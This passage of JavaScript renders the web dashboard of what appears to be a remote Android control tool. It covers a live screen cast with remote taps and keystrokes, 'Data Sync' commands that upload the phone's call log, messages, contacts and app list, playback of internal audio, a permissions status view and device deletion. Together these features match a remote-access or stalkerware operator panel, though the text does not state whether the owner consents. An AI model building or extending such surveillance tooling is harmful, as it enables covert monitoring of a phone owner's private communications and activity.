                style="${fallbackStyle}"
                class="flex flex-col items-center justify-center p-4 text-center space-y-2.5 bg-[#05070c]"
              >
                <div class="w-10 h-10 rounded-xl bg-blue-600/20 border border-blue-500/35 text-sky-300 font-mono-tabular font-bold flex items-center justify-center text-xs">
                  LIVE
                </div>
                <div class="space-y-1">
                  <p class="text-xs font-semibold text-white">Waiting for live screen</p>
                  <p class="text-[11px] text-slate-400 leading-relaxed">
                    Tap <span class="font-mono-tabular text-sky-300">1. Allow</span> then <span class="font-mono-tabular text-emerald-300">2. Start</span> to begin casting.
                  </p>
                </div>
              </div>
            `}
            <div id="remote-screen-dot-layer" class="absolute inset-0 pointer-events-none overflow-hidden">
              ${state.swipeTrail ? buildSwipeTrailMarkup(state.swipeTrail) : buildTapDotMarkup(tapMarker)}
            </div>
          </div>
        </div>

        <div class="${
          isMax
            ? 'row-start-2 px-2.5 sm:px-3 pt-1 pb-1.5'
            : 'row-start-3 md:col-start-2 md:row-start-2 md:border-l md:border-slate-800/80 md:bg-[#0b0e16]/90 px-2.5 sm:px-3 pt-1 pb-1.5 md:px-3 md:pt-1 md:pb-3 md:overflow-y-auto phone-scroll'
        }">
          <div class="w-full ${isMax ? 'max-w-2xl' : 'max-w-lg md:max-w-none'} mx-auto space-y-1.5 md:space-y-2.5">
            ${isMax ? '' : `
            <div class="md:p-2.5 md:rounded-xl md:bg-[#111520] md:border md:border-slate-800/80 space-y-1.5">
              <p class="hidden md:block text-[10px] font-semibold uppercase tracking-wider text-slate-400">Remote Keyboard</p>
              <form id="form-screen-send-msg" class="flex items-center gap-1.5">
                <input
                  id="input-screen-msg"
                  name="text"
                  type="text"
                  maxlength="500"
                  autocomplete="off"
                  placeholder="Type text to send on screen..."
                  class="flex-1 min-w-0 h-7 sm:h-8 px-2.5 text-xs bg-[#10141f] md:bg-[#090b10] border border-slate-800 focus:border-blue-500 focus:outline-none rounded-lg text-white placeholder:text-slate-500"
                />
                <button
                  type="submit"
                  class="h-7 sm:h-8 px-3 text-xs font-semibold bg-blue-600 hover:bg-blue-500 text-white rounded-lg cursor-pointer shrink-0"
                >
                  Send
                </button>
                <button
                  type="button"
                  data-screen-key="ENTER"
                  title="Send Enter / Done key"
                  class="h-7 sm:h-8 px-2.5 text-xs font-mono-tabular font-semibold bg-[#10141f] md:bg-[#090b10] border border-slate-700 hover:border-blue-500/50 text-sky-300 rounded-lg cursor-pointer shrink-0"
                >
                  ↵
                </button>
              </form>
            </div>
            `}
            <div class="${isMax ? '' : 'md:p-2.5 md:rounded-xl md:bg-[#111520] md:border md:border-slate-800/80 md:space-y-1.5'}">
              ${isMax ? '' : `<p class="hidden md:block text-[10px] font-semibold uppercase tracking-wider text-slate-400">Device Keys</p>`}
              <div class="grid ${isMax ? 'grid-cols-5 sm:grid-cols-10 gap-1' : 'grid-cols-5 md:grid-cols-2 gap-1 md:gap-1.5'}">
                ${GLOBAL_ACTION_COMMANDS.map(
                  (item) => `
                    <button
                      type="button"
                      data-global-cmd="${esc(item.cmd)}"
                      data-global-label="${esc(item.label)}"
                      title="${esc(item.label)} (${esc(item.cmd)})"
                      class="py-1.5 px-1.5 ${isMax ? '' : 'md:px-2.5 md:py-2 md:text-left'} text-[9px] sm:text-[10px] ${isMax ? '' : 'md:text-[11px]'} leading-tight font-mono-tabular ${isMax ? '' : 'md:font-sans'} font-medium bg-[#10141f] md:bg-[#0b0e16] border border-slate-800/90 hover:border-blue-500/50 hover:bg-[#171d2c] text-slate-200 rounded-lg cursor-pointer truncate"
                    >
                      ${isMax ? esc(item.shortLabel) : `<span class="md:hidden">${esc(item.shortLabel)}</span><span class="hidden md:inline">${esc(item.label)}</span>`}
                    </button>
                  `
                ).join('')}
              </div>
            </div>
          </div>
        </div>
      </div>
    </div>
  `;
}

function renderCommandsScreen() {
  const deviceLabel = state.status?.deviceName || state.activeUid || 'Device';
  const navActions = GLOBAL_ACTION_COMMANDS.slice(0, 5);
  const systemActions = GLOBAL_ACTION_COMMANDS.slice(5);

  const quickActions = [
    { cmd: 'CAPTURE_SCREEN', target: 'screen', label: 'Capture Screen', desc: 'Instant screenshot' },
    { cmd: 'UPLOAD_ALL', target: 'all', label: 'Sync All Data', desc: 'Full device snapshot' },
    { cmd: 'UPLOAD_STATUS', target: 'status', label: 'Refresh Status', desc: 'Battery & network' },
    { cmd: 'UPLOAD_PERMISSIONS', target: 'permissions', label: 'Permissions', desc: `${state.permissions?.grantedCount ?? 0}/${state.permissions?.totalCount ?? 0} granted` },
  ];

  const dataSyncPresets = [
    { cmd: 'UPLOAD_CALLLOG', target: 'calllog', label: 'Call Log', count: `${state.calllog.length} items` },
    { cmd: 'UPLOAD_MESSAGES', target: 'messages', label: 'Messages', count: `${state.messages.length} items` },
    { cmd: 'UPLOAD_CONTACTS', target: 'contacts', label: 'Contacts', count: `${state.contacts.length} items` },
    { cmd: 'UPLOAD_APPS', target: 'apps', label: 'App List', count: `${state.apps.length} items` },
  ];

  return `
    <div class="min-h-full bg-[#090b10] flex flex-col">
      <div class="sticky top-0 z-10 bg-[#0d111a]/95 backdrop-blur-md px-4 py-3 border-b border-slate-800/80 flex items-center justify-between gap-2">
        <div class="min-w-0">
          <h2 class="text-sm font-bold text-white truncate">Control Center</h2>
          <p class="text-[11px] text-slate-400 truncate">${esc(deviceLabel)}</p>
        </div>
        <button
          type="button"
          data-nav="screen"
          class="px-2.5 py-1.5 text-[11px] font-medium bg-blue-600/20 border border-blue-500/35 text-sky-300 hover:bg-blue-600/30 rounded-lg cursor-pointer shrink-0"
        >
          Live Screen →
        </button>
      </div>

      <div class="p-4 space-y-3.5">
        <section class="p-3.5 rounded-2xl bg-[#111520] border border-slate-800/80 space-y-2.5">
          <div class="flex items-center justify-between">
            <p class="text-xs font-semibold text-white">Device Controls</p>
            <span class="text-[10px] text-slate-400">Navigation & system</span>
          </div>
          <div class="space-y-1.5">
            <p class="text-[10px] font-medium text-slate-400">Navigation</p>
            <div class="grid grid-cols-5 gap-1.5">
              ${navActions
                .map(
                  (item) => `
                  <button
                    type="button"
                    data-global-cmd="${esc(item.cmd)}"
                    data-global-label="${esc(item.label)}"
                    title="${esc(item.label)}"
                    class="py-2.5 px-1 rounded-xl bg-[#0b0e16] border border-slate-800 hover:border-blue-500/45 hover:bg-[#151a28] text-[11px] font-medium text-slate-100 text-center transition-colors cursor-pointer truncate"
                  >
                    ${esc(item.shortLabel)}
                  </button>
                `
                )
                .join('')}
            </div>
          </div>
          <div class="space-y-1.5 pt-1">
            <p class="text-[10px] font-medium text-slate-400">System</p>
            <div class="grid grid-cols-5 gap-1.5">
              ${systemActions
                .map(
                  (item) => `
                  <button
                    type="button"
                    data-global-cmd="${esc(item.cmd)}"
                    data-global-label="${esc(item.label)}"
                    title="${esc(item.label)}"
                    class="py-2.5 px-1 rounded-xl bg-[#0b0e16] border border-slate-800 hover:border-blue-500/45 hover:bg-[#151a28] text-[11px] font-medium text-slate-100 text-center transition-colors cursor-pointer truncate"
                  >
                    ${esc(item.shortLabel)}
                  </button>
                `
                )
                .join('')}
            </div>
          </div>
        </section>

        <section class="p-3.5 rounded-2xl bg-[#111520] border border-slate-800/80 space-y-2.5">
          <div class="flex items-center justify-between">
            <p class="text-xs font-semibold text-white">Quick Actions</p>
            <span class="text-[10px] text-slate-400">Instant device tasks</span>
          </div>
          <div class="grid grid-cols-2 gap-2">
            ${quickActions
              .map(
                (p) => `
                <button
                  type="button"
                  data-send-upload-cmd="${esc(p.cmd)}"
                  data-upload-target="${esc(p.target)}"
                  title="${esc(p.label)} (${esc(p.cmd)})"
                  class="px-3 py-2.5 rounded-xl bg-[#0b0e16] border border-slate-800 hover:border-blue-500/45 hover:bg-[#151a28] text-left transition-colors cursor-pointer"
                >
                  <p class="text-xs font-semibold text-slate-100 truncate">${esc(p.label)}</p>
                  <p class="text-[11px] text-slate-400 truncate mt-0.5">${esc(p.desc)}</p>
                </button>
              `
              )
              .join('')}
          </div>
        </section>

        <section class="p-3.5 rounded-2xl bg-[#111520] border border-slate-800/80 space-y-2.5">
          <div class="flex items-center justify-between">
            <p class="text-xs font-semibold text-white">Data Sync</p>
            <span class="text-[10px] text-slate-400">Refresh cached lists</span>
          </div>
          <div class="grid grid-cols-2 sm:grid-cols-4 gap-2">
            ${dataSyncPresets
              .map(
                (p) => `
                <button
                  type="button"
                  data-send-upload-cmd="${esc(p.cmd)}"
                  data-upload-target="${esc(p.target)}"
                  title="Sync ${esc(p.label)} (${esc(p.cmd)})"
                  class="px-3 py-2.5 rounded-xl bg-[#0b0e16] border border-slate-800 hover:border-blue-500/45 hover:bg-[#151a28] text-left transition-colors cursor-pointer"
                >
                  <p class="text-xs font-semibold text-slate-100 truncate">${esc(p.label)}</p>
                  <p class="text-[11px] font-mono-tabular text-sky-400 truncate mt-0.5">${esc(p.count)}</p>
                </button>
              `
              )
              .join('')}
          </div>
        </section>
      </div>
    </div>
  `;
}

function renderSettingsScreen() {
  const s = state.status;
  if (!s) {
    return `<div class="p-6 text-center text-xs text-slate-400">Loading ${esc(devicePath(state.activeUid, 'status'))}...</div>`;
  }

  const storagePct = Math.min(100, Math.round((s.storageUsedGb / Math.max(1, s.storageTotalGb)) * 100));
  const ramPct = Math.min(100, Math.round((s.ramUsedGb / Math.max(1, s.ramTotalGb)) * 100));
  const batt = Math.round(Number(s.batteryLevel) || 0);

  return `
    <div class="min-h-full bg-[#090b10] flex flex-col">
      <div class="sticky top-0 z-10 bg-[#0d111a]/95 backdrop-blur-md px-4 py-3 border-b border-slate-800/80 flex items-center justify-between gap-2">
        <div>
          <h2 class="text-sm font-bold text-white">System &amp; Permissions</h2>
          <p class="text-[11px] font-mono-tabular text-slate-400">${esc(devicePath(state.activeUid, 'status'))}</p>
        </div>
        <button
          type="button"
          data-send-upload-cmd="UPLOAD_STATUS"
          data-upload-target="status"
          class="px-2.5 py-1.5 text-[11px] font-medium bg-blue-600/20 border border-blue-500/35 text-sky-300 hover:bg-blue-600/30 rounded-lg cursor-pointer shrink-0"
        >
          ↻ Sync Status
        </button>
      </div>

      <div class="p-4 space-y-4">
        <div class="p-3.5 rounded-2xl bg-[#111520] border border-slate-800/80 flex items-center justify-between gap-2">
          <div class="min-w-0">
            <p class="text-xs font-semibold text-white truncate">${esc(s.deviceName)} · ${esc(s.model)}</p>
            <p class="text-[11px] font-mono-tabular text-slate-400 truncate mt-0.5">
              ${esc(s.osVersion)} · Last Seen: ${s.lastSeen ? esc(new Date(Number(s.lastSeen)).toLocaleString()) : '—'}
            </p>
          </div>
          <span class="px-2.5 py-1 rounded-lg text-[11px] font-mono-tabular font-semibold shrink-0 ${s.online ? 'bg-emerald-500/15 border border-emerald-500/40 text-emerald-300' : 'bg-[#0b0e16] border border-slate-800 text-slate-400'}">
            ${s.online ? '● Online' : '○ Offline'}
          </span>
        </div>

        ${(() => {
          const perms = state.permissions;
          const items = perms?.items || [];
          const granted = perms?.grantedCount ?? 0;
          const denied = perms?.deniedCount ?? 0;
          const total = perms?.totalCount ?? 0;
          return `
            <div class="p-3.5 rounded-2xl bg-[#111520] border border-slate-800/80 space-y-2.5">
              <div class="flex items-center justify-between gap-2">
                <div class="min-w-0">
                  <p class="text-xs font-semibold text-white">Permissions Status</p>
                  <p class="text-[11px] font-mono-tabular text-slate-400 truncate mt-0.5">
                    ${granted}/${total} Granted${denied > 0 ? ` · <span class="text-rose-400">${denied} Denied</span>` : ''}${!perms?.hasSource ? ' · Waiting device report' : ''}
                  </p>
                </div>
                <button
                  type="button"
                  data-send-upload-cmd="UPLOAD_PERMISSIONS"
                  data-upload-target="permissions"
                  class="px-2.5 py-1.5 text-[11px] font-medium bg-blue-600/20 border border-blue-500/35 text-sky-300 hover:bg-blue-600/30 rounded-lg cursor-pointer shrink-0"
                >
                  ↻ Refresh
                </button>
              </div>
              <div class="grid grid-cols-1 sm:grid-cols-2 gap-1.5">
                ${items
                  .map((p) => {
                    const badgeText = p.state === 'granted' ? 'GRANTED' : p.state === 'denied' ? 'DENIED' : 'PENDING';
                    const badgeCls =
                      p.state === 'granted'
                        ? 'bg-emerald-500/15 border-emerald-500/40 text-emerald-300'
                        : p.state === 'denied'
                          ? 'bg-rose-500/15 border-rose-500/40 text-rose-300'
                          : 'bg-[#0b0e16] border-slate-700 text-slate-400';
                    const dotCls =
                      p.state === 'granted'
                        ? 'bg-emerald-400'
                        : p.state === 'denied'
                          ? 'bg-rose-400'
                          : 'bg-slate-500';
                    return `
                      <div class="flex items-center justify-between gap-2 px-2.5 py-2 rounded-xl bg-[#0b0e16] border border-slate-800/90">
                        <div class="flex items-center gap-2 min-w-0">
                          <span class="w-2 h-2 rounded-full shrink-0 ${dotCls}"></span>
                          <div class="min-w-0">
                            <p class="text-[11px] font-medium text-slate-100 truncate">${esc(p.label)}</p>
                            ${p.detail ? `<p class="text-[10px] font-mono-tabular text-slate-500 truncate">${esc(p.detail)}</p>` : ''}
                          </div>
                        </div>
                        <span class="px-1.5 py-0.5 text-[9px] font-mono-tabular font-semibold rounded border shrink-0 ${badgeCls}">${badgeText}</span>
                      </div>
                    `;
                  })
                  .join('')}
              </div>
            </div>
          `;
        })()}

        <div class="p-3.5 rounded-2xl bg-[#111520] border border-slate-800/80 space-y-2.5">
          <p class="text-xs font-semibold text-white">Hardware &amp; Network</p>
          <div class="grid grid-cols-2 gap-2 text-xs">
            <div class="p-2.5 rounded-xl bg-[#0b0e16] border border-slate-800">
              <p class="text-[10px] font-mono-tabular text-slate-400">BATTERY</p>
              <p class="font-mono-tabular font-bold mt-0.5 ${s.isCharging ? 'text-emerald-400' : batt <= 20 ? 'text-amber-400' : 'text-white'}">${batt}% ${s.isCharging ? '⚡ Charging' : '· Battery'}</p>
              <p class="text-[10px] font-mono-tabular text-slate-500 mt-0.5">${esc(s.temperatureC)}°C</p>
            </div>
            <div class="p-2.5 rounded-xl bg-[#0b0e16] border border-slate-800">
              <p class="text-[10px] font-mono-tabular text-slate-400">NETWORK</p>
              <p class="font-mono-tabular font-bold text-white mt-0.5">${esc(s.networkType)} (${Number(s.signalStrength) || 0}/4)</p>
              <p class="text-[10px] font-mono-tabular text-slate-400 truncate mt-0.5">${s.wifiConnected ? `Wi-Fi: ${esc(s.wifiName)}` : 'Wi-Fi Off'} · BT ${s.bluetoothOn ? 'On' : 'Off'}</p>
            </div>
          </div>
        </div>

        <div class="p-3.5 rounded-2xl bg-[#111520] border border-slate-800/80 space-y-3">
          <p class="text-xs font-semibold text-white">Storage &amp; Memory</p>
          <div>
            <div class="flex justify-between text-[11px] text-slate-400 mb-1">
              <span>Internal Storage</span>
              <span class="font-mono-tabular text-slate-200">${esc(s.storageUsedGb)} / ${esc(s.storageTotalGb)} GB (${storagePct}%)</span>
            </div>
            <div class="w-full h-1.5 rounded-full bg-[#090b10] overflow-hidden">
              <div class="h-full bg-blue-500" style="width:${storagePct}%"></div>
            </div>
          </div>
          <div>
            <div class="flex justify-between text-[11px] text-slate-400 mb-1">
              <span>System RAM</span>
              <span class="font-mono-tabular text-slate-200">${esc(s.ramUsedGb)} / ${esc(s.ramTotalGb)} GB (${ramPct}%)</span>
            </div>
            <div class="w-full h-1.5 rounded-full bg-[#090b10] overflow-hidden">
              <div class="h-full bg-sky-400" style="width:${ramPct}%"></div>
            </div>
          </div>
        </div>
      </div>
    </div>
  `;
}

function renderDeviceLoadingView() {
  const pct = Math.max(0, Math.min(100, Math.round(state.deviceLoadPercent || 0)));
  return `
    <div class="h-full min-h-[260px] flex items-center justify-center p-5">
      <div class="w-full max-w-sm p-5 rounded-2xl bg-[#111520] border border-slate-800/90 shadow-xl space-y-4">
        <div class="flex items-start justify-between gap-3">
          <div class="min-w-0">
            <p class="text-sm font-bold text-white truncate">Loading Device</p>
            <p class="text-[11px] font-mono-tabular text-slate-400 truncate mt-0.5">/${esc(devicePath(state.activeUid))}</p>
          </div>
          <span id="device-load-percent" class="text-xl font-bold font-mono-tabular text-sky-400 shrink-0">${pct}%</span>
        </div>
        <div class="w-full h-2.5 rounded-full bg-[#090b10] border border-slate-800/80 overflow-hidden">
          <div id="device-load-bar" class="h-full bg-blue-500 transition-all duration-150" style="width:${pct}%"></div>
        </div>
        <p id="device-load-label" class="text-xs font-mono-tabular text-slate-300 truncate">${esc(state.deviceLoadLabel || 'Connecting to device...')}</p>
      </div>
    </div>
  `;
}

function renderPhoneScreen() {
  const viewport = document.getElementById('phone-viewport');
  if (!viewport) return;

  const activeId = document.activeElement?.id;
  const activeSelectionStart = document.activeElement?.selectionStart;

  if (state.deviceLoading) {
    viewport.classList.remove('full-display-active', 'overflow-hidden');
    viewport.classList.add('overflow-y-auto');
    if (document.getElementById('device-load-bar')) {
      updateDeviceLoadingDom();
    } else {
      viewport.innerHTML = renderDeviceLoadingView();
    }
    return;
  }

  viewport.classList.toggle('full-display-active', state.screen === 'screen');
  viewport.classList.toggle('overflow-hidden', state.screen === 'screen');
  viewport.classList.toggle('overflow-y-auto', state.screen !== 'screen');

  if (state.screen === 'home') {
    viewport.innerHTML = renderHomeScreen();
  } else if (state.screen === 'phone') {
    viewport.innerHTML = renderPhoneScreenApp();
  } else if (state.screen === 'messages') {
    viewport.innerHTML = renderMessagesScreen();
  } else if (state.screen === 'contacts') {
    viewport.innerHTML = renderContactsScreen();
  } else if (state.screen === 'apps') {
    viewport.innerHTML = renderAppsScreen();
  } else if (state.screen === 'commands') {
    viewport.innerHTML = renderCommandsScreen();
  } else if (state.screen === 'screen') {
    const existingStage = document.getElementById('remote-screen-stage');
    const existingImg = document.getElementById('remote-screen-image');
    const existingFallback = document.getElementById('remote-screen-fallback');
    const hasSrc = Boolean(state.screenData?.imageSrc);
    const sameImageMode = existingStage && ((hasSrc && existingImg) || (!hasSrc && existingFallback));

    if (sameImageMode && !state.forceScreenRebuild) {
      if (hasSrc && existingImg && state.lastCommittedFrameSrc !== state.screenData.imageSrc) {
        void smoothSwapRemoteScreenImage(state.screenData.imageSrc);
      }
      const sub = document.getElementById('remote-screen-subtitle');
      if (sub && !state.screenStatusFlashTimer) {
        const updatedText = state.screenData?.updatedAt
          ? new Date(Number(state.screenData.updatedAt)).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' })
          : 'Waiting';
        sub.textContent = `${devicePath(state.activeUid, 'screen')} · ${updatedText}`;
      }
      updateCastFlowButtonsDom();
      syncScreenFrameInputsDom();
      updateAudioButtonDom();
      syncRemoteScreenAreaBounds();
      if (!state.swipeTrail?.active) {
        if (state.swipeTrail) {
          renderSwipeTrailLayer(state.swipeTrail);
        } else {
          renderTapDotLayer(state.lastTapMarker);
        }
      }
    } else {
      state.forceScreenRebuild = false;
      viewport.innerHTML = renderLiveScreenView();
      attachRemoteScreenAreaObserver();
    }
  } else if (state.screen === 'settings') {
    viewport.innerHTML = renderSettingsScreen();
  }

  if (activeId) {
    const restored = document.getElementById(activeId);
    if (restored && typeof restored.focus === 'function') {
      restored.focus();
      if (typeof activeSelectionStart === 'number' && typeof restored.setSelectionRange === 'function') {
        try {
          restored.setSelectionRange(activeSelectionStart, activeSelectionStart);
        } catch {
          // Ignore
        }
      }
    }
  }
}

function renderDeviceOverviewAndInspector() {
  const pathEl = document.getElementById('inspector-active-path');
  const jsonEl = document.getElementById('inspector-json-output');
  if (!pathEl || !jsonEl) return;

  const uidDisplay = state.activeUid ? devicePath(state.activeUid) : state.uidBasePath ? `${state.uidBasePath}/{uid}` : '{uid}';
  const tab = state.inspectorTab;

  document.querySelectorAll('.inspector-tab').forEach((btn) => {
    const active = btn.getAttribute('data-inspector-tab') === tab;
    btn.className = `inspector-tab px-3 py-1.5 text-xs font-mono-tabular font-medium rounded-md whitespace-nowrap cursor-pointer ${
      active ? 'bg-blue-600/20 text-sky-300' : 'text-slate-400 hover:text-sky-300'
    }`;
  });

  if (tab === 'status') {
    pathEl.textContent = `${uidDisplay}/status`;
    jsonEl.textContent = state.activeUid
      ? JSON.stringify(state.status || {}, null, 2)
      : 'Select a device UID to inspect Realtime Database nodes.';
  } else if (tab === 'screen') {
    pathEl.textContent = `${uidDisplay}/screen`;
    if (!state.activeUid) {
      jsonEl.textContent = 'Select a device UID to inspect Realtime Database nodes.';
    } else if (!state.screenData) {
      jsonEl.textContent = 'null';
    } else {
      jsonEl.textContent = JSON.stringify(
        {
          ...state.screenData,
          imageSrc: state.screenData.imageSrc
            ? `${state.screenData.imageSrc.slice(0, 96)}... (${state.screenData.imageSrc.length} chars)`
            : '',
        },
        null,
        2
      );
    }
  } else if (tab === 'screenControl') {
    pathEl.textContent = `${uidDisplay}/screenControl`;
    jsonEl.textContent = state.activeUid
      ? JSON.stringify(state.screenControl || {}, null, 2)
      : 'Select a device UID to inspect Realtime Database nodes.';
  } else if (tab === 'permissions') {
    pathEl.textContent = `${uidDisplay}/permissions`;
    jsonEl.textContent = state.activeUid
      ? JSON.stringify(state.permissions || {}, null, 2)
      : 'Select a device UID to inspect Realtime Database nodes.';
  } else if (tab === 'internalAudio') {
    pathEl.textContent = state.activeUid ? `InternalAudio/${state.activeUid}` : 'InternalAudio/{uid}';
    const audioMap = getEffectiveAudioMap();
    if (!state.activeUid) {
      jsonEl.textContent = 'Select a device UID to inspect Realtime Database nodes.';
    } else if (!audioMap) {
      jsonEl.textContent = 'null';
    } else {
      const preview = {};
      for (const [k, v] of Object.entries(audioMap)) {
        if (v && typeof v === 'object') {
          preview[k] = {
            ...v,
            base64: typeof v.base64 === 'string' ? `${v.base64.slice(0, 64)}... (${v.base64.length} chars)` : v.base64,
          };
        } else {
          preview[k] = v;
        }
      }
      jsonEl.textContent = JSON.stringify(preview, null, 2);
    }
  } else {
    pathEl.textContent = `${uidDisplay}/${tab}`;
    const listMap = {
      calllog: state.calllog,
      messages: state.messages,
      contacts: state.contacts,
      apps: state.apps,
      commands: state.commands,
    };
    jsonEl.textContent = state.activeUid
      ? JSON.stringify(listMap[tab] || [], null, 2)
      : 'Select a device UID to inspect Realtime Database nodes.';
  }
}

function renderAll() {
  renderViewStage();
  if (!state.activeUid) {
    renderDeviceUidList();
    return;
  }
  renderPhoneStatusBarAndShade();
  renderPhoneScreen();
  const inspectorModal = document.getElementById('rtdb-inspector-modal');
  if (inspectorModal && !inspectorModal.classList.contains('hidden')) {
    renderDeviceOverviewAndInspector();
  }
}

// --- Static Event Listeners ---
function wireStaticListeners() {
  document.getElementById('btn-dismiss-error')?.addEventListener('click', hideErrorBanner);

  // Passcode Lock Screen & Lock Button
  const lockViewEl = document.getElementById('app-lock-view');
  const lockFormEl = document.getElementById('form-app-unlock');
  const lockInputEl = document.getElementById('input-app-password');
  const lockErrorEl = document.getElementById('app-lock-error');

  lockFormEl?.addEventListener('submit', (e) => {
    e.preventDefault();
    attemptUnlockApp(lockInputEl?.value || '');
  });

  lockInputEl?.addEventListener('input', () => {
    if (lockErrorEl) lockErrorEl.classList.add('hidden');
    if (String(lockInputEl.value || '').trim() === APP_PASSCODE) {
      attemptUnlockApp(lockInputEl.value);
    }
  });

  lockViewEl?.addEventListener('click', (e) => {
    const digitBtn = e.target.closest('[data-pin-digit]');
    if (digitBtn && lockInputEl) {
      if (lockErrorEl) lockErrorEl.classList.add('hidden');
      const digit = digitBtn.getAttribute('data-pin-digit') || '';
      if (lockInputEl.value.length < 16) {
        lockInputEl.value += digit;
      }
      if (lockInputEl.value === APP_PASSCODE) {
        attemptUnlockApp(lockInputEl.value);
      }
      return;
    }

    const actionBtn = e.target.closest('[data-pin-action]');
    if (actionBtn && lockInputEl) {
      if (lockErrorEl) lockErrorEl.classList.add('hidden');
      const act = actionBtn.getAttribute('data-pin-action');
      if (act === 'clear') {
        lockInputEl.value = '';
      } else if (act === 'backspace') {
        lockInputEl.value = lockInputEl.value.slice(0, -1);
      }
      lockInputEl.focus();
    }
  });

  document.getElementById('btn-lock-app')?.addEventListener('click', lockAppSession);
  document.getElementById('btn-refresh-devices')?.addEventListener('click', () => {
    void bootRtdbDirectory();
  });
  document.getElementById('btn-brand-home')?.addEventListener('click', returnToUidList);
  document.getElementById('btn-back-to-uid-list')?.addEventListener('click', (e) => {
    e.stopPropagation();
    returnToUidList();
  });

  // Clickable Device UID List delegation (Stage 1 -> Stage 2 + Delete)
  document.getElementById('device-uid-list')?.addEventListener('click', (e) => {
    const confirmDeleteBtn = e.target.closest('[data-confirm-delete-uid]');
    if (confirmDeleteBtn) {
      const uid = confirmDeleteBtn.getAttribute('data-confirm-delete-uid');
      if (uid) void deleteDeviceFromRtdb(uid);
      return;
    }

    const cancelDeleteBtn = e.target.closest('[data-cancel-delete-uid]');
    if (cancelDeleteBtn) {
      state.confirmDeleteUid = '';
      renderDeviceUidList();
      return;
    }

    const deleteBtn = e.target.closest('[data-delete-uid]');
    if (deleteBtn) {
      const uid = deleteBtn.getAttribute('data-delete-uid');
      if (uid) {
        state.confirmDeleteUid = uid;
        renderDeviceUidList();
      }
      return;
    }

    const rowBtn = e.target.closest('[data-select-uid]');
    if (!rowBtn) return;
    const uid = rowBtn.getAttribute('data-select-uid');
    state.confirmDeleteUid = '';
    if (uid) selectDeviceUid(uid);
  });

  document.getElementById('btn-open-inspector')?.addEventListener('click', () => {
    state.shadeOpen = false;
    renderPhoneStatusBarAndShade();
    renderDeviceOverviewAndInspector();
    document.getElementById('rtdb-inspector-modal')?.classList.remove('hidden');
  });

  document.getElementById('btn-close-inspector')?.addEventListener('click', () => {
    document.getElementById('rtdb-inspector-modal')?.classList.add('hidden');
  });

  // Status bar & shade
  document.getElementById('phone-status-bar')?.addEventListener('click', (e) => {
    if (e.target.closest('#btn-back-to-uid-list')) return;
    state.shadeOpen = !state.shadeOpen;
    renderPhoneStatusBarAndShade();
  });
  document.getElementById('btn-close-shade')?.addEventListener('click', () => {
    state.shadeOpen = false;
    renderPhoneStatusBarAndShade();
  });
  document.getElementById('btn-shade-handle')?.addEventListener('click', () => {
    state.shadeOpen = false;
    renderPhoneStatusBarAndShade();
  });

  document.getElementById('shade-open-system')?.addEventListener('click', () => {
    navigateTo('settings');
  });
  document.getElementById('shade-open-screen')?.addEventListener('click', () => {
    navigateTo('screen');
  });
  document.getElementById('shade-open-commands')?.addEventListener('click', () => {
    navigateTo('commands');
  });

  // Android bottom nav
  document.getElementById('nav-back')?.addEventListener('click', goBack);
  document.getElementById('nav-home')?.addEventListener('click', () => navigateTo('home'));
  document.getElementById('nav-recents')?.addEventListener('click', () => navigateTo('apps'));

  // Inspector tabs
  document.querySelectorAll('.inspector-tab').forEach((btn) => {
    btn.addEventListener('click', () => {
      const tab = btn.getAttribute('data-inspector-tab');
      if (tab) {
        state.inspectorTab = tab;
        renderDeviceOverviewAndInspector();
      }
    });
  });

  // Event Delegation inside Phone Viewport
  const viewport = document.getElementById('phone-viewport');
  if (viewport) {
    viewport.addEventListener('click', async (e) => {
      if (state.screen === 'screen' && state.soundEnabled && state.audioNeedsGesture) {
        unlockScreenAudioContext(true);
      }
      const target = e.target.closest('button, [data-action], [data-nav]');
      if (!target) return;

      const action = target.getAttribute('data-action');
      if (action === 'toggle-screen-sound') {
        if (state.soundEnabled && state.audioNeedsGesture) {
          unlockScreenAudioContext(true);
          return;
        }
        state.soundEnabled = !state.soundEnabled;
        if (state.soundEnabled) {
          state.audioSessionPrimed = false;
          unlockScreenAudioContext(true);
          showPhoneToast('Internal Audio On', state.activeUid ? `InternalAudio/${state.activeUid}` : 'Enabled');
        } else {
          stopAudioPlayback();
          showPhoneToast('Internal Audio Muted', 'Tap speaker icon to resume');
        }
        updateAudioButtonDom();
        return;
      }
      if (action === 'close-thread') {
        state.activeThreadPhone = null;
        return renderPhoneScreen();
      }

      const uploadCmd = target.getAttribute('data-send-upload-cmd');
      if (uploadCmd) {
        const uploadTarget = target.getAttribute('data-upload-target') || 'all';
        return sendDeviceCommand({ command: uploadCmd, target: uploadTarget });
      }

      const castStep = target.getAttribute('data-cast-step');
      if (castStep) {
        return sendCastStepCommand(castStep);
      }

      const screenSize = target.getAttribute('data-screen-size');
      if (screenSize) {
        state.screenSizeMode = screenSize === 'mini' || screenSize === 'max' ? screenSize : 'normal';
        state.forceScreenRebuild = true;
        return renderPhoneScreen();
      }

      const globalCmd = target.getAttribute('data-global-cmd');
      if (globalCmd) {
        const globalLabel = target.getAttribute('data-global-label') || '';
        return sendGlobalActionCommand(globalCmd, globalLabel);
      }

      const screenKey = target.getAttribute('data-screen-key');
      if (screenKey) {
        return sendScreenTapControl({ action: 'key', key: screenKey });
      }

      const nav = target.getAttribute('data-nav');
      if (nav) return navigateTo(nav);

      const launchReqId = target.getAttribute('data-launch-request-id');
      if (launchReqId) {
        const a = state.apps.find((item) => item.id === launchReqId);
        if (a) {
          return sendAppLaunchRequest({
            appName: a.name,
            packageName: a.packageName,
            appId: a.id,
          });
        }
      }

      const phoneTab = target.getAttribute('data-phone-tab');
      if (phoneTab) {
        state.phoneTab = phoneTab === 'missed' ? 'missed' : 'all';
        return renderPhoneScreen();
      }

      const threadPhone = target.getAttribute('data-open-thread');
      if (threadPhone) {
        state.activeThreadPhone = threadPhone;
        renderPhoneScreen();
        await markThreadRead(threadPhone);
        return;
      }

      const toggleContactId = target.getAttribute('data-toggle-contact');
      if (toggleContactId) {
        state.expandedContactId = state.expandedContactId === toggleContactId ? null : toggleContactId;
        return renderPhoneScreen();
      }

      const appCat = target.getAttribute('data-app-cat');
      if (appCat) {
        state.appCategory = appCat;
        return renderPhoneScreen();
      }
    });

    let screenPointerStart = null;
    let swipeRafId = null;
    let latestMoveEvent = null;

    const flushSwipeMoveFrame = () => {
      swipeRafId = null;
      if (!screenPointerStart || !latestMoveEvent) return;
      const start = screenPointerStart;
      const ev = latestMoveEvent;
      const dx = ev.clientX - start.clientX;
      const dy = ev.clientY - start.clientY;
